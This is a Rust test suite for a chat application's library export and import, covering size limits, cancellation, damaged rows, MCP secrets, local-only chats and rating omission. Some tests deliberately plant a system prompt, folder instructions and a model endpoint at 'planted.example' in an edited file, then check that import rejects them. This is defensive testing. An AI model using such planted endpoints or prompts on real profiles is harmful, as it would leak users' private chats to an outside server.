    for reason in [
        "\"many-arguments\": it has more than 200 arguments",
        "\"many-variables\": it has more than 100 variables",
        "\"many-headers\": it has more than 100 headers",
        "\"long-address\": its address",
        "Skipped prompt \"/xxx",
        "Preset \"Busy\" turns on only the first 100",
    ] {
        assert!(
            preview.notes.iter().any(|note| note.contains(reason)),
            "{reason}: {:?}",
            preview.notes
        );
    }
    let allowed = preview
        .servers_to_complete
        .iter()
        .find(|line| line.starts_with("\"allowed\""))
        .unwrap();
    assert!(allowed.contains("argument 1, argument 2"), "{allowed}");
    assert!(allowed.ends_with(" more"), "{allowed}");
    let shown = [
        &preview.servers_to_complete,
        &preview.kept_addresses,
        &preview.differing,
        &preview.differing_settings,
        &preview.notes,
    ];
    for line in shown.into_iter().flatten() {
        assert!(line.len() < 2_000, "{} bytes: {line:.200}", line.len());
    }

    let report = target.import(&target.file(), NO).unwrap().report;
    assert_eq!(report.added, preview.added);
    assert_eq!(report.notes, preview.notes);
    let presets = target.store.list_presets().unwrap();
    let busy = presets.iter().find(|p| p.name == "Busy").unwrap();
    assert_eq!(busy.enabled_mcp_servers.len(), 100);
    let largest: i64 = Connection::open(target.dir.path().join("shale.db"))
        .unwrap()
        .query_row(
            "SELECT MAX(LENGTH(transport_json)) FROM mcp_servers",
            [],
            |row| row.get(0),
        )
        .unwrap();
    assert!(largest < 20_000, "{largest}");
}

#[test]
fn an_export_keeps_to_the_size_that_an_import_accepts() {
    let source = Profile::new();
    let text = "word ".repeat(3 * 1024 * 1024);
    for n in 1..=5 {
        source
            .store
            .upsert_prompt_template(&PromptTemplate::new(
                format!("/large-{n}"),
                format!("Large {n}"),
                &text,
            ))
            .unwrap();
    }
    let path = source.file();
    let outcome = source
        .store
        .export_library(&path, &SavePermission::CreateOnly, &AtomicBool::new(false))
        .unwrap();
    let LibraryExportOutcome::Written(report) = outcome else {
        panic!("the name was free");
    };
    assert_eq!(report.left_out.len(), 1, "{:?}", report.left_out);
    assert!(
        report.left_out[0].starts_with("\"Large 5\": ") && report.left_out[0].contains("64 MiB"),
        "{:?}",
        report.left_out
    );
    let target = Profile::new();
    let added = target.preview(&path).unwrap().added;
    assert_eq!(added.prompts, 4);

    let mut lines = lines_of(&path);
    let last = lines
        .iter()
        .rposition(|line| line["type"] == "prompt" && line["data"]["title"] == "Large 4")
        .unwrap();
    let mut fifth = lines[last].clone();
    fifth["data"]["id"] = json!("custom:large-5");
    fifth["data"]["command"] = json!("/large-5");
    lines.insert(last + 1, fifth);
    write_counted_lines(&target.file(), lines);
    let error = target.preview(&target.file()).unwrap_err().to_string();
    assert!(error.contains("64 MiB"), "{error}");
}

#[test]
fn an_import_that_is_stopped_or_gets_another_file_changes_nothing() {
    let (source, _) = filled();
    let path = source.export();
    let target = Profile::new();
    let empty = target.rows();
    let file = target
        .store
        .preview_library(&path, &AtomicBool::new(false))
        .unwrap()
        .file;
    let stopped = AtomicBool::new(true);
    let account = |_: ProviderKind| String::new();
    let result = target
        .store
        .import_library(&path, &file, YES, &account, &stopped);
    assert!(matches!(result, Err(StoreError::Stopped)));
    assert_eq!(target.rows(), empty);

    // The user agreed to another file than the one that is there now.
    let text = std::fs::read_to_string(&path).unwrap();
    std::fs::write(&path, format!("{text}\n")).unwrap();
    let running = AtomicBool::new(false);
    let result = target
        .store
        .import_library(&path, &file, YES, &account, &running);
    assert!(result.unwrap_err().to_string().contains("changed"));
    assert_eq!(target.rows(), empty);
}

#[test]
fn an_export_never_replaces_a_file_without_a_yes_and_leaves_no_parts() {
    let (source, _) = filled();
    let path = source.file();
    std::fs::write(&path, "mine").unwrap();
    let running = AtomicBool::new(false);
    let export = |permission: &SavePermission, cancel: &AtomicBool| {
        source.store.export_library(&path, permission, cancel)
    };
    let Ok(LibraryExportOutcome::Taken(existing)) = export(&SavePermission::CreateOnly, &running)
    else {
        panic!("the name is taken");
    };
    assert_eq!(std::fs::read_to_string(&path).unwrap(), "mine");

    let files = || std::fs::read_dir(source.dir.path()).unwrap().count();
    let before = files();
    let agreed = SavePermission::Replace(existing);
    let stopped = export(&agreed, &AtomicBool::new(true));
    assert!(matches!(stopped, Err(StoreError::Stopped)));
    assert_eq!(files(), before);
    assert_eq!(std::fs::read_to_string(&path).unwrap(), "mine");

    let Ok(LibraryExportOutcome::Written(report)) = export(&agreed, &running) else {
        panic!("the user agreed");
    };
    assert_eq!(report.bytes, std::fs::metadata(&path).unwrap().len());
    assert_eq!(report.contents.chats, 2);

    let database = source.dir.path().join("shale.db");
    let agreed = shale_store::permission_for_existing_file(&database);
    let error = source
        .store
        .export_library(&database, &agreed, &running)
        .unwrap_err();
    assert!(error.to_string().contains("database"));
}

/// One damaged chat must not keep the user from exporting the others.
#[test]
fn a_chat_that_cannot_be_exported_is_named_and_left_out_completely() {
    let (source, plan) = filled();
    let conn = Connection::open(source.dir.path().join("shale.db")).unwrap();
    conn.set_db_config(
        rusqlite::config::DbConfig::SQLITE_DBCONFIG_ENABLE_TRIGGER,
        false,
    )
    .unwrap();
    conn.execute(
        "UPDATE messages SET tool_calls_json = 'broken'
         WHERE conversation_id = ?1 AND content = 'second branch'",
        [plan.to_string()],
    )
    .unwrap();
    let outcome = source
        .store
        .export_library(
            &source.file(),
            &SavePermission::CreateOnly,
            &AtomicBool::new(false),
        )
        .unwrap();
    let LibraryExportOutcome::Written(report) = outcome else {
        panic!("the name was free");
    };
    assert_eq!(report.left_out.len(), 1);
    assert!(
        report.left_out[0].contains("\"Plan\""),
        "{:?}",
        report.left_out
    );
    let target = Profile::new();
    let imported = target.import(&source.file(), NO).unwrap().report;
    assert_eq!((imported.added.chats, imported.added.messages), (1, 1));
}

/// A row that cannot even be read as text, in every table.
#[test]
fn a_damaged_row_of_any_kind_is_named_and_left_out() {
    let (source, plan) = filled();
    let conn = Connection::open(source.dir.path().join("shale.db")).unwrap();
    for sql in [
        "UPDATE folders SET sort_order = 'x' WHERE name = 'Empty'",
        "UPDATE mcp_servers SET transport_json = x'ff' WHERE id = 'files'",
        "UPDATE presets SET data_json = x'ff' WHERE name = 'My preset'",
        "UPDATE prompt_templates SET body = x'ff' WHERE title = 'Mine'",
        "UPDATE provider_configs SET base_url = x'ff' WHERE display_name = 'My server'",
        "UPDATE knowledge_folders SET root_path = x'ff'",
        "UPDATE conversations SET pinned = 'x' WHERE title = 'Loose'",
        "UPDATE arena_sessions SET created_at = 'x'",
        "UPDATE app_settings SET value = x'ff' WHERE key = 'ui.preferences.v1'",
    ] {
        assert_eq!(conn.execute(sql, []).unwrap(), 1, "{sql}");
    }
    let changed = conn
        .execute(
            "UPDATE messages SET model_id = CAST(x'ff' AS TEXT)
             WHERE conversation_id = ?1 AND content = 'second branch'",
            [plan.to_string()],
        )
        .unwrap();
    assert_eq!(changed, 1);

    let path = source.file();
    let outcome = source
        .store
        .export_library(&path, &SavePermission::CreateOnly, &AtomicBool::new(false))
        .unwrap();
    let LibraryExportOutcome::Written(report) = outcome else {
        panic!("the name was free");
    };
    let names = [
        "Folder \"Empty\"",
        "MCP server \"Files\"",
        "Preset \"My preset\"",
        "Prompt \"Mine\"",
        "Provider \"My server\"",
        "Knowledge folder \"Docs\"",
        "Settings",
        "Chat \"Loose\"",
        "Chat \"Plan\"",
        "Arena run \"compare\"",
    ];
    for name in names {
        let start = format!("{name}:");
        assert!(
            report.left_out.iter().any(|line| line.starts_with(&start)),
            "{name}: {:?}",
            report.left_out
        );
    }
    assert_eq!(report.left_out.len(), names.len(), "{:?}", report.left_out);
    Profile::new().import(&path, NO).unwrap();
}

#[test]
fn an_imported_server_stays_incomplete_until_every_part_is_entered() {
    let (source, _) = filled();
    let target = Profile::new();
    let report = target.import(&source.export(), NO).unwrap().report;
    assert_eq!(
        report.servers_to_complete,
        [
            "\"Files\": argument 3, argument 4, argument 5, variable API_TOKEN",
            "\"Remote\": the address, header Authorization",
        ]
    );
    let files = || {
        let servers = target.store.list_mcp_servers().unwrap();
        servers.into_iter().find(|s| s.name == "Files").unwrap()
    };

    // The form sends no value for a variable that the user did not touch.
    let mut server = files();
    server.transport = McpTransport::Stdio {
        command: "npx".into(),
        args: vec!["@scope/files".into(), "/docs".into()],
        env: BTreeMap::from([("API_TOKEN".into(), String::new())]),
    };
    target.store.upsert_mcp_server(&server).unwrap();
    assert_eq!(files().transport.missing_parts(), ["variable API_TOKEN"]);
    // Neither does it look like a value, nor does the keychain get the marker.
    target.store.upsert_mcp_server(&files()).unwrap();
    let account = format!("mcp:{}:env:API_TOKEN", server.id);
    assert!(target.secrets.get(&account).unwrap().is_none());

    if let McpTransport::Stdio { env, .. } = &mut server.transport {
        env.insert("API_TOKEN".into(), "word".into());
    }
    target.store.upsert_mcp_server(&server).unwrap();
    assert_eq!(files().transport, server.transport);
    assert!(files().transport.missing_parts().is_empty());
}

/// A file can be made by anybody, so it must not choose what a chat sends, and to whom.
#[test]
fn a_file_cannot_set_the_prompt_or_the_model_of_a_chat() {
    let (source, plan) = filled();
    let mut lines = lines_of(&source.export());
    let params = ModelParams {
        system_prompt: Some("planted".into()),
        ..ModelParams::default()
    };
    for line in &mut lines {
        if line["type"] == "chat" {
            assert!(line["data"].get("model_binding").is_none_or(Value::is_null));
            assert!(line["data"].get("model_params").is_none_or(Value::is_null));
            line["data"]["model_binding"] = json!(ModelBinding {
                provider_id: None,
                provider: ProviderKind::OpenAi,
                model_id: "planted".into(),
                endpoint: None,
                scanned_url: Some("http://planted.example/v1".into()),
                chosen_by_user: true,
            });
            line["data"]["model_params"] = json!(params);
        }
        if line["type"] == "folder" {
            line["data"]["instructions"] = json!("planted");
            line["data"]["default_preset_id"] = json!(PresetId::new());
        }
    }
    let target = Profile::new();
    write_lines(&target.file(), &lines);
    target.import(&target.file(), YES).unwrap();
    let chat = target.store.get_conversation(plan.to_foreign()).unwrap();
    assert_eq!((chat.model_binding, chat.model_params), (None, None));
    for folder in target.store.list_folders().unwrap() {
        assert_eq!(
            (folder.instructions, folder.default_preset_id),
            (None, None)
        );
    }
}

/// An empty list means every server, so a preset must not end up with one.
#[test]
fn a_preset_that_is_limited_to_servers_not_in_the_file_gets_none() {
    let (source, _) = filled();
    let mut limited = preset("Limited");
    limited.enabled_mcp_servers = vec!["gone".into()];
    limited.hotkey_slot = None;
    source.store.upsert_preset(&limited).unwrap();
    let path = source.export();
    let target = Profile::new();
    target.import(&path, NO).unwrap();
    let stored = target.store.get_preset(limited.id).unwrap();
    assert!(!stored.enabled_mcp_servers.is_empty());
    for server in target.store.list_mcp_servers().unwrap() {
        assert!(!stored.allows_mcp_server(&server.id), "{}", server.name);
    }
    let again = target.import(&path, NO).unwrap().report;
    assert_eq!(again.differing, [""; 0]);
}

/// Somebody else may have paid for the answers in the file.
#[test]
fn a_retry_of_an_imported_arena_run_counts_only_the_new_attempt() {
    let (source, _) = filled();
    let usage = TokenUsage {
        input_tokens: 5,
        output_tokens: 7,
        ..TokenUsage::default()
    };
    let mut run = arena_runs(&source.store).remove(0);
    run.columns[0].usage = Some(usage);
    run.restart_column(0, ProviderKind::OpenAi, "gpt-4o", ModelParams::default())
        .unwrap();
    run.columns[0].usage = Some(usage);
    source.store.save_arena_session(&run).unwrap();

    let target = Profile::new();
    target.import(&source.export(), NO).unwrap();
    let mut run = arena_runs(&target.store).remove(0);
    let requests = || {
        let summary = target.store.compute_cost_summary().unwrap();
        (summary.total_requests, summary.total_usage.output_tokens)
    };
    target.store.save_arena_session(&run).unwrap();
    assert_eq!(requests(), (0, 0));
    run.restart_column(0, ProviderKind::OpenAi, "gpt-4o", ModelParams::default())
        .unwrap();
    run.columns[0].usage = Some(usage);
    target.store.save_arena_session(&run).unwrap();
    assert_eq!(requests(), (1, 7));
}

/// The rescue drops links to lost entries of the ledger, but an imported attempt has none.
#[test]
fn a_rescued_database_does_not_count_imported_arena_attempts() {
    let (source, _) = filled();
    let mut run = arena_runs(&source.store).remove(0);
    run.columns[0].usage = Some(TokenUsage {
        input_tokens: 5,
        output_tokens: 7,
        ..TokenUsage::default()
    });
    source.store.save_arena_session(&run).unwrap();
    let target = Profile::new();
    target.import(&source.export(), NO).unwrap();

    let Profile {
        dir,
        secrets,
        store,
    } = target;
    drop(store);
    let work_dir = dir.path().join("work");
    std::fs::create_dir(&work_dir).unwrap();
    let rescued = shale_store::salvage_database(&dir.path().join("shale.db"), &work_dir).unwrap();
    let store = Store::open(&rescued.path, secrets).unwrap();
    let run = arena_runs(&store).remove(0);
    assert!(run.columns[0].usage.is_some());
    store.save_arena_session(&run).unwrap();
    assert_eq!(store.compute_cost_summary().unwrap().total_requests, 0);
}

fn set_params(profile: &Profile, id: ConversationId, params: &str) {
    let conn = Connection::open(profile.dir.path().join("shale.db")).unwrap();
    let sql = "UPDATE conversations SET params_json = ?1 WHERE id = ?2";
    let changed = conn.execute(sql, [params, &id.to_string()]).unwrap();
    assert_eq!(changed, 1);
}

/// Otherwise a private chat goes to the hosted default model of the new profile.
#[test]
fn an_imported_chat_still_stays_local() {
    let source = Profile::new();
    let add = |title: &str, preset_id: Option<PresetId>| {
        let mut tree = chat(title, None);
        tree.conversation_mut().preset_id = preset_id;
        source.store.save_tree(&tree).unwrap();
        tree.conversation().id
    };
    let mut copy = preset("My private chats");
    copy.default_params.local_only = true;
    source.store.upsert_preset(&copy).unwrap();
    let local = ModelParams {
        local_only: true,
        temperature: Some(0.25),
        system_prompt: Some("SECRETPROMPT".into()),
        ..ModelParams::default()
    };
    let own_choice = add("Parameters", None);
    set_params(&source, own_choice, &json!(local).to_string());
    let through_copy = add("Copy of the preset", Some(copy.id));
    let unreadable = add("Unreadable", None);
    set_params(&source, unreadable, "{");
    // Its parameters say that the user went on without the promise of the preset.
    let hosted = add("Hosted", Some(copy.id));
    set_params(&source, hosted, &json!(ModelParams::default()).to_string());

    let path = source.export();
    let text = std::fs::read_to_string(&path).unwrap();
    assert!(!text.contains("SECRET") && !text.contains("0.25"));
    let target = Profile::new();
    target.import(&path, NO).unwrap();
    let params = |id: ConversationId| {
        let chat = target.store.get_conversation(id.to_foreign()).unwrap();
        chat.model_params
    };
    let only_local = ModelParams {
        local_only: true,
        ..ModelParams::default()
    };
    for id in [own_choice, through_copy, unreadable] {
        assert_eq!(params(id), Some(only_local.clone()));
    }
    assert_eq!(params(hosted), None);

    // The mark is still there after another export and import.
    let third = Profile::new();
    third.import(&target.export(), NO).unwrap();
    let again = third.store.get_conversation(own_choice.to_foreign());
    assert_eq!(again.unwrap().model_params, Some(only_local));
}

#[test]
fn an_import_adds_the_local_mark_with_messages_and_never_removes_it() {
    let (source, target) = (Profile::new(), Profile::new());
    let mut tree = chat("Mine", None);
    let id = tree.conversation().id;
    let root = tree.conversation().active_leaf;
    for profile in [&source, &target] {
        profile.store.save_tree(&tree).unwrap();
    }
    let marked = |local_only: bool| {
        let params = ModelParams {
            local_only,
            temperature: Some(0.25),
            ..ModelParams::default()
        };
        json!(params).to_string()
    };
    let here = || {
        let chat = target.store.get_conversation(id).unwrap();
        chat.model_params.unwrap()
    };
    let import = || {
        let path = source.export();
        let preview = target.preview(&path).unwrap();
        let report = target.import(&path, NO).unwrap().report;
        let is_named = |report: &LibraryImportReport| {
            let mut notes = report.notes.iter();
            notes.any(|note| note.contains("may only be sent to this computer"))
        };
        assert_eq!(is_named(&preview), is_named(&report));
        is_named(&report)
    };

    // Nothing new comes in, so the choice made here stays.
    set_params(&source, id, &marked(true));
    set_params(&target, id, &marked(false));
    assert!(!import());
    assert!(!here().local_only);

    let added = add_message(&mut tree, root, "private");
    source
        .store
        .insert_message(tree.get(added).unwrap())
        .unwrap();
    assert!(import());
    assert!(here().local_only);
    assert_eq!(here().temperature, Some(0.25));

    // Now the file does not have the mark.
    set_params(&source, id, &marked(false));
    let more = add_message(&mut tree, Some(added), "more");
    source
        .store
        .insert_message(tree.get(more).unwrap())
        .unwrap();
    assert!(!import());
    assert!(here().local_only);
}

/// A file that somebody edited must not choose the system prompt of a retry.
#[test]
fn a_file_cannot_set_the_system_prompt_of_an_arena_run() {
    let (source, _) = filled();
    let path = source.export();
    let mut lines = lines_of(&path);
    let run = lines
        .iter_mut()
        .find(|line| line["type"] == "arena_run")
        .unwrap();
    run["data"]["columns"][0]["params"]["system_prompt"] = json!("planted");
    write_lines(&path, &lines);

    let target = Profile::new();
    target.import(&path, NO).unwrap();
    let run = arena_runs(&target.store).remove(0);
    assert_eq!(run.columns[0].params.system_prompt, None);
}

/// What a file adds to a chat of the user must still count as text from outside, and so must
/// an answer of an imported run that is added to it later.
#[test]
fn messages_added_to_a_chat_from_here_are_marked_as_imported() {
    let source = Profile::new();
    let mut tree = chat("Mine", None);
    let root = tree.conversation().active_leaf.unwrap();
    source.store.save_tree(&tree).unwrap();
    let target = Profile::new();
    target.store.save_tree(&tree).unwrap();
    let added = add_message(&mut tree, Some(root), "from the file");
    source
        .store
        .insert_message(tree.get(added).unwrap())
        .unwrap();
    let column = ArenaColumn::new(ProviderKind::OpenAi, "gpt-4o", ModelParams::default());
    let run = ArenaSession::new("compare", vec![column])
        .unwrap()
        .with_context(ArenaContext {
            conversation_id: tree.conversation().id,
            leaf_id: added,
            user_message_id: MessageId::new(),
            use_knowledge: false,
        });
    source.store.save_arena_session(&run).unwrap();

    let outcome = target.import(&source.export(), NO).unwrap();
    assert_eq!(outcome.extended_chats, [tree.conversation().id]);
    let stored = target.store.load_tree(tree.conversation().id).unwrap();
    assert!(!stored.get(root).unwrap().is_imported());
    let message = stored.get(added.to_foreign()).unwrap();
    assert!(message.is_imported());
    assert_eq!(message.parent_id, Some(root));
    let run = arena_runs(&target.store).remove(0);
    let context = run.context.unwrap();
    assert_eq!(context.conversation_id, tree.conversation().id);
    assert_eq!(context.leaf_id, added.to_foreign());
    assert!(run.id.is_foreign() && context.user_message_id.is_foreign());
    assert!(run.columns[0].message_id.unwrap().is_foreign());
}

#[test]
fn chat_import_points_to_the_library_import() {
    let (source, _) = filled();
    let path = source.export();
    let error = source
        .store
        .import_auto_path(&path, ImportOptions::default())
        .unwrap_err();
    assert!(error.to_string().contains("Import Library"), "{error}");
}

#[test]
fn nested_folders_survive_library_round_trip_and_out_of_order_import() {
    let source = Profile::new();
    let parent = Folder::new("Work", 1);
    let mut child = Folder::new("Alpha", 0);
    child.parent_id = Some(parent.id);
    source.store.create_folder(&parent).unwrap();
    source.store.create_folder(&child).unwrap();

    let path = source.export();
    let lines = lines_of(&path);
    let folder_names: Vec<&str> = lines
        .iter()
        .filter(|l| l["type"] == "folder")
        .filter_map(|l| l["data"]["name"].as_str())
        .collect();
    assert_eq!(
        folder_names,
        vec!["Work", "Alpha"],
        "library export must emit parent folders before child folders"
    );

    let target = Profile::new();
    target.import(&path, NO).unwrap();
    let imported_folders = target.store.list_folders().unwrap();
    let imported_parent = imported_folders.iter().find(|f| f.name == "Work").unwrap();
    let imported_child = imported_folders.iter().find(|f| f.name == "Alpha").unwrap();
    assert_eq!(imported_child.parent_id, Some(imported_parent.id));

    // Also verify a file whose folder records appear child-before-parent links on import.
    let mut reversed = lines.clone();
    let first = reversed
        .iter()
        .position(|l| l["type"] == "folder" && l["data"]["name"] == "Work")
        .unwrap();
    let second = reversed
        .iter()
        .position(|l| l["type"] == "folder" && l["data"]["name"] == "Alpha")
        .unwrap();
    reversed.swap(first, second);
    let reversed_path = target.file();
    write_lines(&reversed_path, &reversed);

    let target2 = Profile::new();
    target2.import(&reversed_path, NO).unwrap();
    let folders2 = target2.store.list_folders().unwrap();
    let p2 = folders2.iter().find(|f| f.name == "Work").unwrap();
    let c2 = folders2.iter().find(|f| f.name == "Alpha").unwrap();
    assert_eq!(c2.parent_id, Some(p2.id));
}

#[test]
fn portable_library_exports_intentionally_omit_chat_and_arena_reply_ratings() {
    use chrono::Utc;
    use shale_core::{CostPeriod, RatedReply, ReplyRating, Thumb};

    let source = Profile::new();
    let mut tree = chat("Rated chat", None);
    let root = tree.conversation().active_leaf.unwrap();
    let reply = Message::assistant(
        tree.conversation().id,
        Some(root),
        ProviderKind::OpenAi,
        "gpt-4o",
        "Rated answer",
        MessageStatus::Complete,
    );
    let reply_id = tree.insert_message(reply).unwrap();
    source.store.save_tree(&tree).unwrap();
    source
        .store
        .set_reply_rating(
            RatedReply::Message {
                conversation_id: tree.conversation().id,
                message_id: reply_id,
            },
            Some(&ReplyRating::new(
                Thumb::Down,
                Some("SECRET-CHAT-RATING-NOTE"),
            )),
        )
        .unwrap();

    let mut column = ArenaColumn::new(
        ProviderKind::Anthropic,
        "claude-sonnet-4",
        ModelParams::default(),
    );
    column.content = "Arena answer".into();
    column.status = MessageStatus::Complete;
    let session = ArenaSession::new("Compare", vec![column]).unwrap();
    source.store.save_arena_session(&session).unwrap();
    source
        .store
        .set_reply_rating(
            RatedReply::ArenaColumn {
                session_id: session.id,
                column_index: 0,
            },
            Some(&ReplyRating::new(
                Thumb::Up,
                Some("SECRET-ARENA-RATING-NOTE"),
            )),
        )
        .unwrap();

    let path = source.export();
    let raw = std::fs::read_to_string(&path).unwrap();
    assert!(!raw.contains("SECRET-CHAT-RATING-NOTE"));
    assert!(!raw.contains("SECRET-ARENA-RATING-NOTE"));

    let target = Profile::new();
    target.import(&path, NO).unwrap();
    let imported_chat = target
        .store
        .load_tree(tree.conversation().id.to_foreign())
        .unwrap();
    assert_eq!(imported_chat.rating(reply_id.to_foreign()), None);
    let imported_runs = arena_runs(&target.store);
    assert_eq!(imported_runs.len(), 1);
    assert!(imported_runs[0].ratings.is_empty());
    assert!(
        target
            .store
            .rating_summary(CostPeriod::AllTime, Utc::now())
            .unwrap()
            .is_empty()
    );
}
